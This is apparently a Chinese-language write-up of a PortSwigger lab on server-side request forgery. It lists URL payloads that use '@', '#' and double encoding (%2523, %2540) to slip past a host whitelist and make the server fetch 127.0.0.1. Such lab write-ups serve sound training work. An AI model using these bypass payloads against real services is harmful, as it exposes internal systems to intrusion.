## 🎯 1. 漏洞概述
SSRF漏洞导致服务器被当作跳板，访问内网敏感资产。

## 🛠️ 2. 复现环境
- **靶场地址**: PortSwigger 
- **防御机制**: 黑名单过滤 / 白名单校验 
- **测试工具**: Burp Suite 

## 🔍 3. 攻击面发现与测试过程
### 3.1 寻找输入点
靶场给了一个白名单stock.weliketoshop.net，根据一个已知的白名单访问内部服务器完成渗透

### 3.2 基线测试（测试防御机制）
利用@分隔字符和#截断字符不断测试burp反馈，利用 %2540等双重编码绕开检测，测试代码如下：
stockApi=http://127.0.0.1#@stock.weliketoshop.net/
http://stock.weliketoshop.net%2540127.0.0.1/
stockApi=http://127.0.0.1%2540stock.weliketoshop.net/
http://127.0.0.1%23@stock.weliketoshop.net/
stockApi=http://127.0.0.1%2523%2540stock.weliketoshop.net/
等等
## 💥 4. 终极 Payload 与破局思路
最终payload:http://127.0.0.1%2523%40stock.weliketoshop.net/ 
<img width="1917" height="457" alt="image" src="https://github.com/user-attachments/assets/eae51e67-4060-4324-b981-fdf08fdd22cb" />


**核心逻辑剖析：**
利用@把白名单stock.weliketoshop.net放在后置位通过检测，在利用双重编码%2523注释掉不需要的内容，让服务器只访问本地地址127.0.0.1。

